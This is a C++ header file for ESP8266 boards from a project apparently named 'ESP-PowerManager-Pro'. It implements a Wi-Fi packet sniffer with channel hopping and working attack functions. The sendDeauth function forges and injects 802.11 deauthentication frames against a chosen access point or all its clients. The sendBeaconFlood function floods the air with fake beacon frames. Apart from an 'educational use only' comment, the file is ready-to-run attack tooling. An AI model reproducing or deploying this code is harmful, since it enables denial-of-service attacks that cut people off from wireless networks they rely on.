/*
 * ESP-PowerManager-Pro — packet_tools.h
 * Developer: Farhan | ffjisan804@gmail.com
 * WARNING: For ethical/educational use ONLY on networks you own.
 */
#pragma once
#include <Arduino.h>
#include "../config.h"

#ifdef ESP8266
extern "C" {
  #include "user_interface.h"
  int wifi_send_pkt_freedom(uint8_t *buf, int len, bool sys_seq);
}
#endif

struct PacketStats {
  uint32_t total;
  uint32_t mgmt;
  uint32_t data;
  uint32_t ctrl;
  uint32_t deauth;
  uint32_t beacon;
  uint32_t probe;
};

struct AttackTarget {
  uint8_t  bssid[6];
  uint8_t  client[6];
  uint8_t  channel;
  String   ssid;
  bool     broadcastMode;
};

class PacketTools {
public:
  void         begin();
  void         startSniffer(uint8_t channel = 1);
  void         stopSniffer();
  void         hopChannel();
  bool         sendDeauth(AttackTarget& target, int count = 10);
  bool         sendBeaconFlood(String ssid, uint8_t channel, int count = 5);
  PacketStats  getStats()     { return _stats; }
  String       statsToJSON();
  bool         isSniffing()   { return _sniffing; }
  bool         isAttacking()  { return _attacking; }
  void         stopAttack()   { _attacking = false; }
  static void  ICACHE_RAM_ATTR packetHandler(uint8_t* buf, uint16_t len);

private:
  PacketStats  _stats;
  bool         _sniffing  = false;
  bool         _attacking = false;
  uint8_t      _channel   = 1;
  uint32_t     _lastHop   = 0;

  static PacketTools* _instance;

  void _buildDeauthFrame(uint8_t* frame, uint8_t* bssid, uint8_t* dst);
  void _buildBeaconFrame(uint8_t* frame, const char* ssid, uint8_t channel);
};

PacketTools* PacketTools::_instance = nullptr;
extern PacketTools packetTools;

inline void PacketTools::begin() {
  _instance = this;
  memset(&_stats, 0, sizeof(_stats));
  Serial.println(F("[PKT] Packet Tools initialized"));
}

inline void PacketTools::startSniffer(uint8_t channel) {
  _channel  = channel;
  _sniffing = true;
  memset(&_stats, 0, sizeof(_stats));
  #ifdef ESP8266
    wifi_set_opmode(STATION_MODE);
    wifi_promiscuous_enable(0);
    wifi_set_promiscuous_rx_cb(packetHandler);
    wifi_set_channel(_channel);
    wifi_promiscuous_enable(1);
  #endif
  Serial.printf("[PKT] Sniffer started on ch%d\n", _channel);
}

inline void PacketTools::stopSniffer() {
  _sniffing = false;
  #ifdef ESP8266
    wifi_promiscuous_enable(0);
  #endif
  Serial.println(F("[PKT] Sniffer stopped"));
}

inline void PacketTools::hopChannel() {
  if (!_sniffing) return;
  uint32_t now = millis();
  if (now - _lastHop < CHANNEL_HOP_DELAY) return;
  _channel = (_channel % MAX_CHANNELS) + 1;
  #ifdef ESP8266
    wifi_set_channel(_channel);
  #endif
  _lastHop = now;
}

inline void ICACHE_RAM_ATTR PacketTools::packetHandler(uint8_t* buf, uint16_t len) {
  if (!_instance || !_instance->_sniffing || len < 28) return;
  _instance->_stats.total++;
  uint8_t frameType = buf[12] & 0xFC;
  switch (frameType >> 4) {
    case 0x0: _instance->_stats.mgmt++;  break;
    case 0x1: _instance->_stats.ctrl++;  break;
    case 0x2: _instance->_stats.data++;  break;
  }
  uint8_t subtype = (buf[12] >> 4) & 0x0F;
  if (frameType == 0xC0) _instance->_stats.deauth++;
  if (subtype  == 0x08)  _instance->_stats.beacon++;
  if (subtype  == 0x04 || subtype == 0x05) _instance->_stats.probe++;
}

inline void PacketTools::_buildDeauthFrame(uint8_t* f, uint8_t* bssid, uint8_t* dst) {
  f[0]=0xC0; f[1]=0x00;           // Frame Control: Deauth
  f[2]=0x00; f[3]=0x00;           // Duration
  memcpy(&f[4],  dst,   6);       // Destination
  memcpy(&f[10], bssid, 6);       // Source (AP)
  memcpy(&f[16], bssid, 6);       // BSSID
  f[22]=0x00; f[23]=0x00;         // Sequence
  f[24]=0x07; f[25]=0x00;         // Reason: Class 3
}

inline bool PacketTools::sendDeauth(AttackTarget& tgt, int count) {
  #ifdef ESP8266
    _attacking = true;
    uint8_t broadcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
    uint8_t frame[26];
    _buildDeauthFrame(frame, tgt.bssid,
      tgt.broadcastMode ? broadcast : tgt.client);
    wifi_set_channel(tgt.channel);
    for (int i = 0; i < count && _attacking; i++) {
      wifi_send_pkt_freedom(frame, sizeof(frame), 0);
      delay(2);
      yield();
    }
    _attacking = false;
    Serial.printf("[PKT] Sent %d deauth frames to ch%d\n", count, tgt.channel);
    return true;
  #else
    Serial.println(F("[PKT] Deauth not supported on ESP32 without patched SDK"));
    return false;
  #endif
}

inline bool PacketTools::sendBeaconFlood(String ssid, uint8_t channel, int count) {
  #ifdef ESP8266
    _attacking = true;
    uint8_t frame[109];
    memset(frame, 0, sizeof(frame));
    frame[0]=0x80; frame[1]=0x00; // Beacon
    frame[2]=0x00; frame[3]=0x00;
    for (int j=4; j<10; j++)  frame[j]=0xFF; // DA broadcast
    for (int j=10; j<16; j++) frame[j]=random(0xFF); // SA random
    for (int j=16; j<22; j++) frame[j]=random(0xFF); // BSSID
    frame[34]=0x64; frame[35]=0x00; // Beacon interval
    frame[36]=0x31; frame[37]=0x04; // Capabilities
    frame[38]=0x00; // SSID tag
    uint8_t len = min((int)ssid.length(), 32);
    frame[39]=len;
    memcpy(&frame[40], ssid.c_str(), len);
    wifi_set_channel(channel);
    for (int i = 0; i < count && _attacking; i++) {
      wifi_send_pkt_freedom(frame, 40 + len, 0);
      delay(5);
      yield();
    }
    _attacking = false;
    return true;
  #else
    return false;
  #endif
}

inline String PacketTools::statsToJSON() {
  char buf[256];
  snprintf(buf, sizeof(buf),
    "{\"total\":%lu,\"mgmt\":%lu,\"data\":%lu,\"ctrl\":%lu,"
    "\"deauth\":%lu,\"beacon\":%lu,\"probe\":%lu,"
    "\"sniffing\":%s,\"channel\":%d}",
    (unsigned long)_stats.total,
    (unsigned long)_stats.mgmt,
    (unsigned long)_stats.data,
    (unsigned long)_stats.ctrl,
    (unsigned long)_stats.deauth,
    (unsigned long)_stats.beacon,
    (unsigned long)_stats.probe,
    _sniffing ? "true" : "false",
    _channel
  );
  return String(buf);
}

PacketTools packetTools;
